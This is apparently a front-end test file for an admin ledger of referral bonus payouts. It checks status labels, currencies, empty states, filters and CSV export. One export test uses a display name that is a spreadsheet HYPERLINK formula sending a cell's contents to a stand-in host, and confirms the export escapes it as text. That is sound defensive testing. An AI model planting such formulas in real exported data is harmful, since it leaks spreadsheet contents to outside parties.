// @vitest-environment happy-dom
import { QueryClient, QueryClientProvider } from "@tanstack/react-query";
import {
  cleanup,
  render,
  screen,
  waitFor,
  within,
} from "@testing-library/react";
import userEvent from "@testing-library/user-event";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";

/**
 * The payout ledger: every referral bonus actually paid.
 *
 * In production this starts EMPTY — the payout engine is still gated off — so
 * the two empty states are tested as carefully as the rows. "Nothing has been
 * paid yet" and "nothing matches what you typed" are different facts, and a
 * screen that says the wrong one sends somebody looking for a bug that is not
 * there.
 */

const api = vi.hoisted(() => ({
  getReferralPayouts: vi.fn(),
  getReferralReceipt: vi.fn(),
}));

vi.mock("@/lib/api/adminModulesApi", () => api);
vi.mock("react-hot-toast", () => ({
  default: { error: vi.fn(), success: vi.fn() },
}));
// The real CSV builder runs; only the browser download is captured.
const csvDownload = vi.hoisted(() => ({ downloadCsv: vi.fn() }));
vi.mock("@/lib/csvExport", async (importOriginal) => ({
  ...(await importOriginal<typeof import("@/lib/csvExport")>()),
  downloadCsv: csvDownload.downloadCsv,
}));

import ReferralPayoutsLedger from "./ReferralPayoutsLedger";

function renderLedger() {
  const queryClient = new QueryClient({
    defaultOptions: { queries: { retry: false } },
  });
  return render(
    <QueryClientProvider client={queryClient}>
      <ReferralPayoutsLedger />
    </QueryClientProvider>,
  );
}

function setViewport(widthPx: number) {
  Object.defineProperty(window, "innerWidth", {
    configurable: true,
    writable: true,
    value: widthPx,
  });
}

const ROW = {
  id: "p1",
  state: "paid",
  paidAt: "2026-09-09T00:00:00.000Z",
  conversionId: "4419023",
  inviterId: "u3",
  inviterName: "charlie_lee_3",
  friendId: "u1",
  friendName: "alice_smith_1",
  bonus: 32,
  bonusCurrency: "THB" as string | null,
};

/**
 * 18B (#4812, R119): a row may carry the clawback's mark, as the parser maps
 * it.
 */
type Row = typeof ROW & { takenBack?: "open" | "final" };

function page(rows: Row[] = [ROW]) {
  return {
    data: rows,
    page: 1,
    totalPages: 1,
    total: rows.length,
    limit: 20,
  };
}

beforeEach(() => {
  api.getReferralPayouts.mockResolvedValue(page());
});

afterEach(() => {
  setViewport(1280);
  cleanup();
});

describe("ReferralPayoutsLedger layout", () => {
  it("given a desktop width > then the six columns are shown in order", async () => {
    setViewport(1280);
    renderLedger();
    await waitFor(() => {
      expect(screen.getAllByRole("columnheader")).toHaveLength(6);
    });
    expect(
      screen.getAllByRole("columnheader").map((th) => th.textContent),
    ).toEqual([
      "Inviter",
      "Friend",
      "Conversion",
      "Bonus",
      "Status",
      "Actions",
    ]);
  });

  /*
   * #3484 S2b: a bonus still waiting for the partner is in the ledger, and it is
   * labelled as waiting, never as paid.
   */
  it("given a bonus still waiting for the partner > then its status says so, not paid", async () => {
    setViewport(1280);
    api.getReferralPayouts.mockResolvedValue(
      page([{ ...ROW, id: "p2", state: "pending", paidAt: "" }]),
    );
    renderLedger();
    const row = (await screen.findByText("charlie_lee_3")).closest("tr");
    expect(
      within(row as HTMLElement).getByText("Waiting for partner"),
    ).toBeInTheDocument();
    expect(
      within(row as HTMLElement).queryByText("Paid"),
    ).not.toBeInTheDocument();
  });

  it("given a voided bonus > then its status says voided", async () => {
    setViewport(1280);
    api.getReferralPayouts.mockResolvedValue(
      page([{ ...ROW, id: "p3", state: "voided", paidAt: "" }]),
    );
    renderLedger();
    const row = (await screen.findByText("charlie_lee_3")).closest("tr");
    expect(within(row as HTMLElement).getByText("Voided")).toBeInTheDocument();
  });

  /*
   * 18B (#4812, R119): a paid bonus the clawback took back stays paid and in
   * every total (founder, R119). Its status says so beside the amount, and the
   * amount stays whole.
   */
  it("given paid bonuses taken back > then each status says so beside its whole amount (R119)", async () => {
    setViewport(1280);
    api.getReferralPayouts.mockResolvedValue(
      page([
        { ...ROW, id: "p6", inviterName: "open_inviter", takenBack: "open" },
        { ...ROW, id: "p7", inviterName: "final_inviter", takenBack: "final" },
        { ...ROW, id: "p8", inviterName: "kept_inviter" },
      ]),
    );
    renderLedger();
    const rowOf = async (name: string) => {
      const row = (await screen.findByText(name)).closest("tr");
      if (!row) throw new Error(`no row for ${name}`);
      return within(row as HTMLElement);
    };
    const open = await rowOf("open_inviter");
    const final = await rowOf("final_inviter");
    const kept = await rowOf("kept_inviter");

    expect(open.getByText("Paid, taken back")).toBeInTheDocument();
    expect(open.getByText("32")).toBeInTheDocument();
    expect(final.getByText("Paid, taken back (final)")).toBeInTheDocument();
    expect(final.getByText("32")).toBeInTheDocument();
    expect(kept.getByText("Paid")).toBeInTheDocument();
    expect(kept.queryByText(/taken back/)).not.toBeInTheDocument();
  });

  it("given a phone width and a paid bonus taken back > then its card says so beside its whole amount (R119)", async () => {
    setViewport(800);
    api.getReferralPayouts.mockResolvedValue(
      page([{ ...ROW, takenBack: "final" }]),
    );
    renderLedger();
    const card = await screen.findByRole("article");
    expect(
      within(card).getByText("Paid, taken back (final)"),
    ).toBeInTheDocument();
    expect(within(card).getByText("32 THB")).toBeInTheDocument();
  });

  /*
   * The date lives in the receipt, not here — the owner's call, 2026-09-13. The
   * range filter above the table still narrows by it, so a period can be picked
   * without the column being on screen.
   */
  it("given a row > then it carries no paid date of its own", async () => {
    setViewport(1280);
    renderLedger();
    await screen.findByText("charlie_lee_3");
    expect(screen.queryByText("9 Sept 2026")).not.toBeInTheDocument();
  });

  it("given a row > then it shows both parties, the purchase and the money", async () => {
    setViewport(1280);
    renderLedger();
    const row = await screen.findByRole("row", { name: /charlie_lee_3/ });
    expect(within(row).getByText("alice_smith_1")).toBeInTheDocument();
    expect(within(row).getByText("4419023")).toBeInTheDocument();
    expect(within(row).getByText("32")).toBeInTheDocument();
    expect(within(row).getByText("THB")).toBeInTheDocument();
  });

  /*
   * #4361: a row prints the currency its bonus was credited in, from its bonus
   * row. One whose currency cannot be read says so, and is never shown as THB.
   */
  it("given a bonus credited in USD > then its row prints USD, never THB", async () => {
    setViewport(1280);
    api.getReferralPayouts.mockResolvedValue(
      page([{ ...ROW, bonus: 1.5, bonusCurrency: "USD" }]),
    );
    renderLedger();
    const row = await screen.findByRole("row", { name: /charlie_lee_3/ });
    expect(within(row).getByText("USD")).toBeInTheDocument();
    expect(within(row).queryByText("THB")).not.toBeInTheDocument();
  });

  it("given a bonus whose currency cannot be read > then its row says so, never THB", async () => {
    setViewport(1280);
    api.getReferralPayouts.mockResolvedValue(
      page([{ ...ROW, bonusCurrency: null }]),
    );
    renderLedger();
    const row = await screen.findByRole("row", { name: /charlie_lee_3/ });
    expect(within(row).getByText("currency unknown")).toBeInTheDocument();
    expect(within(row).queryByText("THB")).not.toBeInTheDocument();
  });

  it("given a phone width > then each card prints its bonus in its own currency", async () => {
    setViewport(800);
    api.getReferralPayouts.mockResolvedValue(
      page([{ ...ROW, bonus: 1.5, bonusCurrency: "USD" }]),
    );
    renderLedger();
    const card = await screen.findByRole("article");
    expect(within(card).getByText("1.5 USD")).toBeInTheDocument();
  });

  it("given a phone width and a bonus whose currency cannot be read > then its card says so, never THB", async () => {
    setViewport(800);
    api.getReferralPayouts.mockResolvedValue(
      page([{ ...ROW, bonusCurrency: null }]),
    );
    renderLedger();
    const card = await screen.findByRole("article");
    expect(within(card).getByText("32 currency unknown")).toBeInTheDocument();
    expect(within(card).queryByText(/THB/)).not.toBeInTheDocument();
  });

  /*
   * Support is handed an order number and needs to reach the payment it caused.
   * Copying it beats reading 7 digits back over the phone.
   */
  it("given a row > then the conversion id can be copied", async () => {
    setViewport(1280);
    renderLedger();
    await screen.findByText("4419023");
    expect(
      screen.getByRole("button", { name: /copy conversion id/i }),
    ).toBeInTheDocument();
  });

  it("given a phone width > then each payment is a card, not a table row", async () => {
    setViewport(800);
    renderLedger();
    expect(await screen.findByRole("article")).toBeInTheDocument();
    expect(screen.queryByRole("columnheader")).not.toBeInTheDocument();
  });
});

describe("ReferralPayoutsLedger empty states", () => {
  /*
   * The state production is in today: the engine is gated off and nothing has
   * been paid. Saying "no results" here would read as a broken screen.
   */
  it("given nothing paid and no filter > then it says no bonus has been paid yet", async () => {
    api.getReferralPayouts.mockResolvedValue(page([]));
    setViewport(1280);
    renderLedger();
    expect(
      await screen.findByText(/no referral bonus has been paid yet/i),
    ).toBeInTheDocument();
  });

  it("given a search that matches nothing > then it says so about the search", async () => {
    api.getReferralPayouts.mockResolvedValue(page([]));
    setViewport(1280);
    renderLedger();
    await screen.findByText(/no referral bonus has been paid yet/i);

    await userEvent.type(
      screen.getByPlaceholderText(/conversion id or user id/i),
      "4419023",
    );

    expect(
      await screen.findByText(/nothing matches/i, undefined, { timeout: 3000 }),
    ).toBeInTheDocument();
  });
});

describe("ReferralPayoutsLedger filters", () => {
  it("given a conversion id typed in > then it is sent as the search", async () => {
    setViewport(1280);
    renderLedger();
    await screen.findByText("charlie_lee_3");

    await userEvent.type(
      screen.getByPlaceholderText(/conversion id or user id/i),
      "4419023",
    );

    await waitFor(
      () => {
        expect(api.getReferralPayouts).toHaveBeenCalledWith(
          expect.objectContaining({ search: "4419023" }),
        );
      },
      { timeout: 3000 },
    );
  });

  it("given a date range > then both ends are sent", async () => {
    setViewport(1280);
    renderLedger();
    await screen.findByText("charlie_lee_3");

    // Exact labels: a loose /to/i also matches other controls on the toolbar.
    // flatpickr fields commit a typed value on blur, so the second field needs
    // to lose focus before the filter carries both ends.
    await userEvent.type(screen.getByLabelText("From"), "2026-09-01");
    await userEvent.type(screen.getByLabelText("To"), "2026-09-30");
    await userEvent.tab();

    await waitFor(
      () => {
        expect(api.getReferralPayouts).toHaveBeenCalledWith(
          expect.objectContaining({ from: "2026-09-01", to: "2026-09-30" }),
        );
      },
      { timeout: 3000 },
    );
  });
});

describe("ReferralPayoutsLedger receipt", () => {
  it("given View on a payment > then that friend's conversions open", async () => {
    api.getReferralReceipt.mockResolvedValue({
      inviter: { id: "u3", name: "charlie_lee_3" },
      friend: { id: "u1", name: "alice_smith_1", createdAt: ROW.paidAt },
      maxConversions: 10,
      lines: [
        {
          conversion_id: "4419023",
          paid_at: ROW.paidAt,
          friend_received: 214,
          percent: 15,
          bonus: 32,
        },
      ],
      totals: { conversions: 1, friendReceived: 214, earned: 32 },
    });
    setViewport(1280);
    renderLedger();
    await userEvent.click(
      await screen.findByRole("button", { name: /actions/i }),
    );
    await userEvent.click(
      await screen.findByRole("menuitem", { name: "View" }),
    );

    await waitFor(() => {
      expect(api.getReferralReceipt).toHaveBeenCalledWith("u1");
    });
  });
});

describe("ReferralPayoutsLedger CSV export", () => {
  it("given a display name a spreadsheet would run as a formula > then the export keeps the columns and opens it as text", async () => {
    setViewport(1280);
    const row = {
      ...ROW,
      inviterName: '=HYPERLINK("https://x.test/?"&B2,"open")',
      friendName: "Lee, Ann",
    };
    api.getReferralPayouts.mockResolvedValue(page([row]));
    renderLedger();
    await screen.findByText("Lee, Ann");

    await userEvent.click(screen.getByRole("button", { name: "Export CSV" }));

    await waitFor(() => {
      expect(csvDownload.downloadCsv).toHaveBeenCalledTimes(1);
    });
    const [filename, csv] = csvDownload.downloadCsv.mock.calls[0] as [
      string,
      string,
    ];
    expect(filename).toBe("referral-payouts.csv");
    expect(csv.split("\r\n")).toEqual([
      "paid_at,inviter,inviter_id,friend,friend_id,conversion_id,bonus,status,currency,taken_back",
      '2026-09-09T00:00:00.000Z,"\'=HYPERLINK(""https://x.test/?""&B2,""open"")",u3,"Lee, Ann",u1,4419023,32,paid,THB,',
    ]);
  });

  /*
   * #3484 S2b: a bonus still waiting for the partner exports with no paid date and
   * says pending, so a period total cannot read it as money paid.
   */
  it("given a bonus still waiting for the partner > then the export leaves its paid date empty and says pending", async () => {
    setViewport(1280);
    api.getReferralPayouts.mockResolvedValue(
      page([{ ...ROW, id: "p2", state: "pending", paidAt: "" }]),
    );
    csvDownload.downloadCsv.mockClear();
    renderLedger();
    await screen.findByText("charlie_lee_3");

    await userEvent.click(screen.getByRole("button", { name: "Export CSV" }));

    await waitFor(() => {
      expect(csvDownload.downloadCsv).toHaveBeenCalledTimes(1);
    });
    const [, csv] = csvDownload.downloadCsv.mock.calls[0] as [string, string];
    expect(csv.split("\r\n")[1]).toBe(
      ",charlie_lee_3,u3,alice_smith_1,u1,4419023,32,pending,THB,",
    );
  });

  /*
   * #4361: the bonus column no longer claims THB for every row. Each row names
   * its own currency in a last column, so every column before it keeps its
   * place, and one that cannot be read says unknown.
   */
  it("given bonuses in USD and in a currency that cannot be read > then the export names each row's currency", async () => {
    setViewport(1280);
    api.getReferralPayouts.mockResolvedValue(
      page([
        { ...ROW, id: "p4", bonus: 1.5, bonusCurrency: "USD" },
        { ...ROW, id: "p5", bonusCurrency: null },
      ]),
    );
    csvDownload.downloadCsv.mockClear();
    renderLedger();
    await screen.findAllByText("charlie_lee_3");

    await userEvent.click(screen.getByRole("button", { name: "Export CSV" }));

    await waitFor(() => {
      expect(csvDownload.downloadCsv).toHaveBeenCalledTimes(1);
    });
    const [, csv] = csvDownload.downloadCsv.mock.calls[0] as [string, string];
    expect(csv.split("\r\n").slice(1)).toEqual([
      "2026-09-09T00:00:00.000Z,charlie_lee_3,u3,alice_smith_1,u1,4419023,1.5,paid,USD,",
      "2026-09-09T00:00:00.000Z,charlie_lee_3,u3,alice_smith_1,u1,4419023,32,paid,unknown,",
    ]);
  });

  /*
   * 18B: a paid bonus the clawback took back exports as paid, as it stays,
   * with `open` or `final` in a last `taken_back` column, so every column
   * before it keeps its place. Any other bonus leaves it empty
   * (founder, 1 Nov 2026, #4812).
   */
  it("given paid bonuses taken back open and final > then the last column says so, empty for the rest, and every earlier column keeps its place (founder, 1 Nov 2026, #4812)", async () => {
    setViewport(1280);
    api.getReferralPayouts.mockResolvedValue(
      page([
        { ...ROW, id: "p6", takenBack: "open" },
        { ...ROW, id: "p7", takenBack: "final" },
        { ...ROW, id: "p8", state: "pending", paidAt: "" },
      ]),
    );
    csvDownload.downloadCsv.mockClear();
    renderLedger();
    await screen.findAllByText("charlie_lee_3");

    await userEvent.click(screen.getByRole("button", { name: "Export CSV" }));

    await waitFor(() => {
      expect(csvDownload.downloadCsv).toHaveBeenCalledTimes(1);
    });
    const [, csv] = csvDownload.downloadCsv.mock.calls[0] as [string, string];
    const [header, ...rows] = csv.split("\r\n");
    expect(header?.split(",")).toEqual([
      "paid_at",
      "inviter",
      "inviter_id",
      "friend",
      "friend_id",
      "conversion_id",
      "bonus",
      "status",
      "currency",
      "taken_back",
    ]);
    expect(rows).toEqual([
      "2026-09-09T00:00:00.000Z,charlie_lee_3,u3,alice_smith_1,u1,4419023,32,paid,THB,open",
      "2026-09-09T00:00:00.000Z,charlie_lee_3,u3,alice_smith_1,u1,4419023,32,paid,THB,final",
      ",charlie_lee_3,u3,alice_smith_1,u1,4419023,32,pending,THB,",
    ]);
  });
});
